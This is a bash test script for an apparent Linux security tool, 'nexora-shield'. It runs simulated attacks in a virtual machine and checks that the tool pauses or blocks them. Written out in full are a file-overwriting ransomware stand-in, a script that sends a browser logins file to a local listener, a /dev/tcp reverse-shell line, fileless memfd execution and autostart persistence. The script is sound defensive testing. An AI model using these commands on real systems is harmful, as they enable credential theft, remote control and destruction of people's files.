# Runs inside the virtual machine of shield.sh. The "attacks" only touch files that
# they made themselves, and only talk to this same machine.
set -uo pipefail
check() { if (eval "$2") >/tmp/check.log 2>&1; then echo "ok   shield: $1"; else echo "FAIL shield: $1"; tail -n 12 /tmp/check.log | cut -c1-300; journalctl -u nexora-shield -n 3 --no-pager -o cat | cut -c1-250; fi; }
useradd -m sam; useradd -m other
home=/home/sam; docs=$home/Documents
sam() { runuser -u sam -- env HOME=$home LANG=C.UTF-8 "$@"; }
field() { nexora-shield list --machine | awk -F'\t' -v n="$1" 'NR == 1 { print $n }'; }
# Whether the last thing seen is of this kind, in this state. Waits a little.
last() { for _ in $(seq 60); do [[ "$(field 4) $(field 3)" == "$1 $2" ]] && return 0; sleep 0.1; done; nexora-shield list; return 1; }
count() { nexora-shield list --machine | wc -l; }
documents() { rm -rf "$docs"; sam mkdir -p "$docs"; sam python - "$docs" "$1" <<'PY'
import os, sys
for i in range(int(sys.argv[2])):
    with open(f"{sys.argv[1]}/lettre {i:03}.pdf", "wb") as file: file.write(b"%PDF-1.7\n" + os.urandom(20000))
PY
}
intact() { local n=0 f; for f in "$docs"/*.pdf; do [[ "$(head -c 4 "$f" 2>/dev/null)" != %PDF ]] || n=$((n + 1)); done; echo $n; }
state() { ps -o stat= -p "$1" | cut -c1; }
# "runuser" stops itself with the program that it started, and waits to be woken up.
wake() { pkill -CONT -x runuser; sleep 0.5; }

echo "     $(uname -r), security: $(cat /sys/kernel/security/lsm)"
ip link set lo up; ip link add far type dummy; ip addr add 203.0.113.1/24 dev far; ip link set far up
documents 60

check 'off: says so, and starts nothing by itself' 'nexora-shield status; [[ $? == 3 ]] && nexora-shield status --machine | grep -x on=0 && ! systemctl is-enabled nexora-shield'
bench() { python - "$1" <<'PY'
import os, sys, time
best = 9e9
for _ in range(5):
    begin = time.perf_counter()
    for _ in range(100000): os.close(os.open(sys.argv[1], os.O_RDONLY))
    best = min(best, time.perf_counter() - begin)
print(round(best * 10000))
PY
}
system_off=$(bench /usr/bin/env); own_off=$(sam bash -c "$(declare -f bench); bench '$docs/lettre 001.pdf'")
check 'on: the kernel accepts it' 'nexora-shield on || { journalctl -u nexora-shield --no-pager | tail -n 40; false; }'
check 'on: runs, and at the next start too' 'nexora-shield status | grep "Bouclier : allumé" && systemctl is-enabled nexora-shield && nexora-shield status --machine | grep -x on=1'
systemctl is-active --quiet nexora-shield || { journalctl -u nexora-shield --no-pager | tail -n 60; echo "END shield"; exit 0; }
system_on=$(bench /usr/bin/env); own_on=$(sam bash -c "$(declare -f bench); bench '$docs/lettre 001.pdf'")
echo "     opening a file, in ns: system $system_off -> $system_on, personal $own_off -> $own_on"
check 'cost: less than 2 microseconds for each file opened' '(( system_on - system_off < 2000 && own_on - own_off < 2000 ))'

# Ordinary work first: a shield that cries wolf gets turned off.
sam tee "$home/travail.sh" >/dev/null <<'WORK'
set -e
cd "$HOME"; mkdir -p travail; cd travail
cp -r ../Documents copie; for i in $(seq 60); do seq 3000 >"note $i.txt"; done
gzip -k note*.txt; gzip -f note*.txt; gunzip -f note*.gz
sed -i 's/1/un/' note*.txt
zip -qr tout.zip copie; rm -rf copie; python -m zipfile -e tout.zip .
tar czf tout.tgz note*.txt; tar xzf tout.tgz
for f in copie/*.pdf; do openssl enc -aes-256-ctr -pass pass:x -pbkdf2 -in "$f" -out "$f.enc"; done
git init -q depot; cd depot; git config user.name sam; git config user.email sam@example.org
cp ../note*.txt .; git add .; git commit -qm un; sed -i 's/2/deux/' *.txt; git commit -qam deux; git checkout -q HEAD~1; git checkout -q -
WORK
check 'ordinary work: archives, encrypted copies, Git, no alert' 'timeout 90 runuser -u sam -- env HOME=$home bash $home/travail.sh </dev/null || { ps -eo stat,wchan:30,args | grep -v "\[" | tail -n 9; false; }; sleep 6; nexora-shield list --machine; (( $(count) == 0 ))'

sam tee "$home/facture.py" >/dev/null <<'PY'
import os, sys, time
for name in sorted(os.listdir(sys.argv[1])):
    path = os.path.join(sys.argv[1], name)
    size = os.path.getsize(path)
    with open(path, "r+b") as file: file.write(os.urandom(size))
    os.rename(path, path + ".locked")
    time.sleep(0.005)
PY
sam mkdir -p "$home/Downloads"
documents 400
sam python "$home/facture.py" "$docs" >/tmp/ransom.log 2>&1 & sleep 0.3; pid=$(pgrep -f 'python /home/sam/facture.py' | tail -n 1)
check 'ransomware: put on pause' 'last ransom paused'
sleep 1; saved=$(intact)
echo "     documents saved: $saved of 400"
check 'ransomware: most documents are saved' '(( saved >= 340 ))'
check 'ransomware: really stopped' '[[ "$(state $pid)" == T ]] && sleep 1 && (( $(intact) == saved ))'
check 'ransomware: said in the journal, with the script and not Python' 'journalctl -u nexora-shield SYSLOG_FACILITY=4 --no-pager | grep "shield-alert: id=[0-9]* user=$(id -u sam) kind=ransom state=paused files=[0-9]* kept=0 program=/home/sam/facture.py"'
check 'the person sees it, another account does not' 'sam nexora-shield list | grep "facture.py.*EN PAUSE\|EN PAUSE.*facture.py" && runuser -u other -- nexora-shield list | grep "Rien à signaler"'
check 'nobody but the administrator lets it go on' '! sam python -c "
import socket, sys
s = socket.socket(socket.AF_UNIX); s.connect(\"/run/nexora-shield/socket\"); s.send(b\"allow $(field 1)\"); answer = s.recv(999).decode(); print(answer); sys.exit(answer.startswith(\"error\"))" && ! runuser -u other -- nexora-shield stop "$(field 1)" && [[ "$(state $pid)" == T ]]'
check 'it cannot be turned off while something waits' '! nexora-shield off && nexora-shield status | grep "en pause : 1"'
check 'a crash of the service does not free it' 'systemctl kill -s KILL nexora-shield; sleep 8; [[ "$(state $pid)" == T ]] && nexora-shield status | grep "en pause : 1"'
check 'the person ends it' 'sam nexora-shield stop "$(field 1)" && wake; [[ "$(state $pid)" != T && "$(field 3)" == stopped ]] && ! kill -0 $pid'

documents 200
sam tee "$home/range.sh" >/dev/null <<'SH'
for f in "$1"/*.pdf; do openssl enc -aes-256-ctr -pass pass:x -pbkdf2 -in "$f" -out "$f.crypt" && rm "$f"; done
SH
sam bash "$home/range.sh" "$docs" >/tmp/range.log 2>&1 & sleep 0.3; pid=$(pgrep -f 'bash /home/sam/range.sh' | tail -n 1)
check 'ransomware: one small program per file' 'last ransom paused && [[ "$(field 5)" == /home/sam/range.sh ]]'
sleep 0.5; echo "     documents saved: $(intact) of 200"
check 'allowed: it goes on to the end' '(( $(intact) > 100 )) && nexora-shield allow "$(field 1)" && wake && for _ in $(seq 100); do kill -0 $pid 2>/dev/null || break; sleep 0.2; done; echo "left: $(intact)"; (( $(intact) <= 5 ))'
documents 60; before=$(count)
check 'allowed: also the next time' 'timeout 40 runuser -u sam -- bash "$home/range.sh" "$docs"; sleep 2; nexora-shield list --machine | head -n 3; (( $(count) == before && $(intact) == 0 ))'
echo '# changed' >>"$home/range.sh"; documents 200
sam bash "$home/range.sh" "$docs" >/dev/null 2>&1 &
check 'allowed: not after somebody changed it' 'last ransom paused'
nexora-shield stop "$(field 1)" >/dev/null; wake

# A listener on this machine plays the server of the thief.
sam mkdir -p "$home/.mozilla/firefox/a.default"; echo '{"logins": "fake"}' | sam tee "$home/.mozilla/firefox/a.default/logins.json" >/dev/null
sam tee "$home/jeu.py" >/dev/null <<'PY'
import socket, sys, time
data = open("/home/sam/.mozilla/firefox/a.default/logins.json", "rb").read()
time.sleep(0.2)
s = socket.create_connection(("203.0.113.1", 8000), 3)
s.sendall(data)
PY
timeout 20 nc -l 203.0.113.1 8000 >/tmp/stolen & sleep 0.3
sam python "$home/jeu.py" >/tmp/thief.log 2>&1 &
check 'thief of passwords: put on pause' 'last passwords paused || { cat /tmp/thief.log; false; }'
check 'thief of passwords: nothing left this machine' 'sleep 1; [[ ! -s /tmp/stolen ]] && nexora-shield list | head -n 1 | grep "Le noyau a refusé la connexion"'
nexora-shield stop "$(field 1)" >/dev/null; wake; pkill nc; sleep 0.3
mkdir -p /opt/firefox; cp /usr/bin/python3 /opt/firefox/firefox; before=$(count)
timeout 10 nc -l 203.0.113.1 8000 >/tmp/stolen & sleep 0.3
check 'a browser reads its own passwords and connects' 'sam /opt/firefox/firefox - <"$home/jeu.py"; sleep 0.5; [[ -s /tmp/stolen ]] && (( $(count) == before ))'
pkill nc; sleep 0.3

timeout 20 nc -l 203.0.113.1 4444 >/tmp/shell </dev/null & sleep 0.3
echo 'exec 3<>/dev/tcp/203.0.113.1/4444; bash -i <&3 >&3 2>&3' >"$home/mise-a-jour.sh"
sam setsid bash "$home/mise-a-jour.sh" >/dev/null 2>&1 &
check 'remote orders: put on pause' 'last remote paused'
nexora-shield stop "$(field 1)" >/dev/null; wake; pkill nc; sleep 0.3

cp /usr/bin/true "$home/virus"; chown sam: "$home/virus"
check 'known virus: runs before' 'sam "$home/virus"'
check 'known virus: the kernel refuses to start it' 'sam nexora-shield forbid "$home/virus" && ! sam "$home/virus" && last known seen'
check 'known virus: refused under another name too' 'mv "$home/virus" "$home/photo" && ! sam "$home/photo"; mv "$home/photo" "$home/virus"'
check 'known virus: still refused after a restart' 'systemctl restart nexora-shield && ! sam "$home/virus"'
check 'known virus: allowed again' 'sam nexora-shield permit "$home/virus" && sam "$home/virus"'
check 'nobody blocks a program of the system' '! sam nexora-shield forbid /usr/bin/true && /usr/bin/true && ! sam nexora-shield forbid /etc/shadow'

sam tee "$home/cache.py" >/dev/null <<'PY'
import os
place = os.memfd_create("x")
os.write(place, open("/usr/bin/nc", "rb").read())
os.execve(place, ["nc", "-z", "203.0.113.1", "9"], os.environ)
PY
check 'a program that is not on the disk contacts the Internet' 'sam python "$home/cache.py"; last hidden seen && [[ "$(field 5)" == /memfd%3Ax ]]'
sam tee "$home/Downloads/outil.sh" >/dev/null <<'SH'
mkdir -p ~/.config/autostart; echo x >~/.config/autostart/outil.desktop; sleep 0.3
SH
check 'a downloaded program that wants to come back' 'sam bash "$home/Downloads/outil.sh"; last startup seen'
module="$(find "/usr/lib/modules/$(uname -r)" -name 'nlmon.ko*' | head -n 1)"
check 'a driver from elsewhere' 'if [[ "$module" == *.zst ]]; then zstd -dqf "$module" -o /tmp/pilote.ko; else cp "$module" /tmp/pilote.ko; fi; insmod /tmp/pilote.ko; last driver seen'

check 'bad orders are refused' '! nexora-shield stop 9999 && ! nexora-shield stop abc && ! nexora-shield nothing && ! nexora-shield allow'
check 'strange orders do not stop the service' 'sam python - <<"PY"
import os, socket
for order in [b"", b"\n", os.urandom(8000), b"stop " + b"9" * 7000, b"forbid /dev/zero", b"forbid /proc/self/mem", b"allow -1"] * 20:
    s = socket.socket(socket.AF_UNIX); s.connect("/run/nexora-shield/socket"); s.send(order or b" "); s.shutdown(1); s.recv(999)
many = [socket.socket(socket.AF_UNIX) for _ in range(200)]
for s in many: s.connect("/run/nexora-shield/socket")
PY
sleep 6; nexora-shield status | grep allumé'
check 'nothing was missed' 'nexora-shield status --machine | tee /dev/stderr | grep -x lost=0'
main=$(systemctl show -P MainPID nexora-shield); wakes() { awk '/ctxt_switches/ { n += $2 } END { print n }' "/proc/$main/status"; }
begin=$(wakes); sleep 10; idle=$(( $(wakes) - begin ))
memory=$(( $(systemctl show -P MemoryCurrent nexora-shield) / 1048576 ))
echo "     memory: $(awk '/VmRSS/ { print $2 }' "/proc/$main/status") kB for the engine, $memory MB with the kernel part; woke up $idle times in 10 s at rest; processor since the start: $(systemctl show -P CPUUsageNSec nexora-shield | awk '{ print $1 / 1e9 }') s"
check 'at rest: light' '(( memory < 40 && idle < 30 ))'
check 'off: gone, and everything works' 'nexora-shield off && ! systemctl is-active nexora-shield && documents 20 && sam python "$home/facture.py" "$docs" && (( $(intact) == 0 ))'
check 'the kernel said nothing strange' '! dmesg --level=emerg,alert,crit,err | grep -i "bpf\|BUG\|oops\|rcu"'
echo "END shield"
